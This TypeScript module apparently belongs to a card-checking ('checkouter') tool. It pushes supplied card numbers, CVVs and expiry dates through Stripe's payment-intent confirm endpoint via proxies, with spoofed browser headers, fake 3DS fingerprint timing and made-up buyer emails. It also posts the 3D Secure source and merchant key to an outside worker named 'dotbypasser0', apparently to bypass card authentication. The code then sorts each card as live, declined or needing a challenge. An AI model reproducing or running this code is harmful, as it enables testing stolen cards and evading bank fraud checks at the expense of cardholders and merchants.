import { baseHeaders, proxiedFetch, randUuid, userAgent } from "@/integrations/checkouters/common";
import type { RawOutcome } from "@/models/checkouter";

function asRecord(value: unknown): Record<string, unknown> {
  return value && typeof value === "object" && !Array.isArray(value) ? (value as Record<string, unknown>) : {};
}

const threeDsWorkerUrl = "https://premium.dotbypasser0.workers.dev/v1/3ds2/authenticate";

type IntentInput = {
  readonly card: { readonly number: string; readonly cvv: string; readonly month: number; readonly year: number };
  readonly fetch: typeof fetch;
  readonly proxyUrl?: string;
  readonly email?: string;
  readonly name?: string;
  readonly country?: string;
};

type AddressOverrides = {
  readonly addressLine1?: string;
  readonly city?: string;
  readonly state?: string;
  readonly postalCode?: string;
};

async function run3ds2(
  input: IntentInput,
  source: string,
  serverTransId: string | undefined,
  merchant: string | undefined,
  pk: string,
  intentId: string,
  clientSecret: string,
): Promise<RawOutcome | undefined> {
  try {
    const fingerprintData = serverTransId
      ? Buffer.from(JSON.stringify({ threeDSServerTransID: serverTransId })).toString("base64")
      : "";
    const now = Date.now();
    const frontendExecution = Buffer.from(
      JSON.stringify({
        fingerprintOutcome: "captured",
        fingerprintCompletedAt: now,
        fingerprintTimeout: 7,
        fingerprintStartedAt: now - 4000,
      }),
    ).toString("base64");
    if (merchant && fingerprintData) {
      await proxiedFetch(
        input.fetch,
        input.proxyUrl,
        `https://hooks.stripe.com/3d_secure_2/fingerprint/${merchant}/${source}`,
        {
          method: "POST",
          headers: {
            ...baseHeaders(),
            Accept:
              "text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
            "Cache-Control": "no-cache",
            Pragma: "no-cache",
            "Content-Type": "application/x-www-form-urlencoded",
            Origin: "https://methodurl.vcas.visa.com",
            Referer: "https://methodurl.vcas.visa.com/",
            Priority: "u=0, i",
            "sec-fetch-dest": "iframe",
            "sec-fetch-mode": "navigate",
            "sec-fetch-site": "cross-site",
            "sec-fetch-storage-access": "active",
            "Upgrade-Insecure-Requests": "1",
          },
          body: new URLSearchParams({ threeDSMethodData: fingerprintData }).toString(),
          signal: AbortSignal.timeout(15000),
        },
      ).catch(() => undefined);
    }
    const browser = {
      fingerprintAttempted: true,
      fingerprintData,
      challengeWindowSize: null,
      threeDSCompInd: "Y",
      browserJavaEnabled: false,
      browserJavascriptEnabled: true,
      browserLanguage: "en-US",
      browserColorDepth: "24",
      browserScreenHeight: "864",
      browserScreenWidth: "1536",
      browserTZ: "-330",
      browserUserAgent: userAgent,
    };
    const body = new URLSearchParams({
      source,
      browser: JSON.stringify(browser),
      "one_click_authn_device_support[hosted]": "false",
      "one_click_authn_device_support[same_origin_frame]": "false",
      "one_click_authn_device_support[spc_eligible]": "true",
      "one_click_authn_device_support[webauthn_eligible]": "true",
      "one_click_authn_device_support[publickey_credentials_get_allowed]": "true",
      frontend_execution: frontendExecution,
      key: pk,
    });
    await proxiedFetch(input.fetch, input.proxyUrl, threeDsWorkerUrl, {
      method: "POST",
      headers: {
        ...baseHeaders(),
        Accept: "application/json",
        "Cache-Control": "no-cache",
        Pragma: "no-cache",
        "Content-Type": "application/x-www-form-urlencoded",
        Origin: "https://js.stripe.com",
        Referer: "https://js.stripe.com/",
        Priority: "u=1, i",
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "cross-site",
      },
      body: body.toString(),
      signal: AbortSignal.timeout(30000),
    });
    const piResponse = await proxiedFetch(
      input.fetch,
      input.proxyUrl,
      `https://api.stripe.com/v1/payment_intents/${intentId}?is_stripe_sdk=false&client_secret=${encodeURIComponent(clientSecret)}&key=${encodeURIComponent(pk)}`,
      { headers: { Accept: "application/json" }, signal: AbortSignal.timeout(15000) },
    );
    const pi = asRecord(await piResponse.json().catch(() => ({})));
    const status = String(pi.status ?? "unknown");
    if (status === "succeeded" || status === "requires_capture") return { status: "succeeded", message: "Payment completed successfully." };
    if (status === "processing") return { status: "processing", message: "Payment is processing." };
    if (status === "requires_payment_method") {
      return { status: "failed", message: String(asRecord(pi.last_payment_error).message ?? "The card was declined by the issuing bank.") };
    }
    return undefined;
  } catch {
    return undefined;
  }
}

export async function payStripeIntentConfirm(
  input: IntentInput & { readonly email?: string; readonly name?: string; readonly country?: string },
  stripeKey: string,
  intentId: string,
  clientSecret: string,
  returnUrl: string,
  origin: string,
  overrides: AddressOverrides,
): Promise<RawOutcome> {
  const guid = randUuid();
  const muid = randUuid().replace(/-/g, "");
  const sid = randUuid().replace(/-/g, "");
  const clientSessionId = randUuid();
  const expiryYear = String(input.card.year).length === 2 ? `20${input.card.year}` : String(input.card.year);
  const email = (input.email ?? `buyer${Date.now()}@gmail.com`).trim();
  const name = (input.name ?? "@WASVICTUS").trim();
  const country = (input.country ?? "US").toUpperCase();

  const params = new URLSearchParams({
    return_url: returnUrl,
    "payment_method_data[billing_details][email]": email,
    "payment_method_data[billing_details][address][country]": country,
    "payment_method_data[billing_details][name]": name,
    "payment_method_data[type]": "card",
    "payment_method_data[card][number]": input.card.number.replace(/\s/g, ""),
    "payment_method_data[card][cvc]": input.card.cvv,
    "payment_method_data[card][exp_year]": expiryYear,
    "payment_method_data[card][exp_month]": String(Math.trunc(input.card.month)),
    "payment_method_data[allow_redisplay]": "unspecified",
    "payment_method_data[payment_user_agent]": "stripe.js/52bec4df19; stripe-js-v3/52bec4df19; payment-element; deferred-intent; autopm",
    "payment_method_data[referrer]": origin,
    "payment_method_data[client_attribution_metadata][client_session_id]": clientSessionId,
    "payment_method_data[client_attribution_metadata][merchant_integration_source]": "elements",
    "payment_method_data[client_attribution_metadata][merchant_integration_subtype]": "payment-element",
    "payment_method_data[client_attribution_metadata][merchant_integration_version]": "2021",
    "payment_method_data[client_attribution_metadata][payment_intent_creation_flow]": "deferred",
    "payment_method_data[client_attribution_metadata][payment_method_selection_flow]": "automatic",
    "payment_method_data[guid]": guid,
    "payment_method_data[muid]": muid,
    "payment_method_data[sid]": sid,
    expected_payment_method_type: "card",
    "client_context[currency]": "usd",
    "client_context[mode]": "payment",
    use_stripe_sdk: "true",
    key: stripeKey,
    client_secret: clientSecret,
  });
  if (overrides.addressLine1) params.set("payment_method_data[billing_details][address][line1]", overrides.addressLine1.trim());
  if (overrides.city) params.set("payment_method_data[billing_details][address][city]", overrides.city.trim());
  if (overrides.state) params.set("payment_method_data[billing_details][address][state]", overrides.state.trim());
  else if (country === "US") params.set("payment_method_data[billing_details][address][state]", "NY");
  if (overrides.postalCode) params.set("payment_method_data[billing_details][address][postal_code]", overrides.postalCode.trim());

  const response = await proxiedFetch(input.fetch, input.proxyUrl, `https://api.stripe.com/v1/payment_intents/${intentId}/confirm`, {
    method: "POST",
    headers: {
      ...baseHeaders(),
      Accept: "application/json",
      "Content-Type": "application/x-www-form-urlencoded",
      Origin: "https://js.stripe.com",
      Referer: "https://js.stripe.com/",
      "sec-fetch-dest": "empty",
      "sec-fetch-mode": "cors",
      "sec-fetch-site": "same-site",
    },
    body: params.toString(),
    signal: AbortSignal.timeout(20000),
  });
  const data = asRecord(await response.json().catch(() => ({})));
  if (response.status !== 200 || data.error) {
    const err = asRecord(data.error);
    return { status: "failed", message: String(err.message ?? "Payment failed.") };
  }
  const piStatus = String(data.status ?? "unknown");
  const nextAction = asRecord(data.next_action);
  if (piStatus === "succeeded" || piStatus === "requires_capture") {
    return { status: "succeeded", message: "Payment completed successfully." };
  }
  if (piStatus === "requires_action" || piStatus === "requires_source_action" || Object.keys(nextAction).length > 0) {
    const sdk = asRecord(nextAction.use_stripe_sdk);
    const threeDsSource = sdk.three_d_secure_2_source ?? sdk.source;
    const serverTransId = sdk.server_transaction_id;
    const merchant = sdk.merchant;
    if (sdk.type === "stripe_3ds2_fingerprint" && typeof threeDsSource === "string") {
      const settled = await run3ds2(
        input,
        threeDsSource,
        typeof serverTransId === "string" ? serverTransId : undefined,
        typeof merchant === "string" ? merchant : undefined,
        stripeKey,
        intentId,
        clientSecret,
      );
      if (settled) return settled;
    }
    return { status: "requires_action", message: "The card requires 3D Secure (interactive challenge required)." };
  }
  if (piStatus === "processing") {
    return { status: "processing", message: "Payment is processing." };
  }
  const lastErr = asRecord(data.last_payment_error);
  return {
    status: "failed",
    message: String(lastErr.message ?? `Payment could not be completed (status: ${piStatus}).`),
  };
}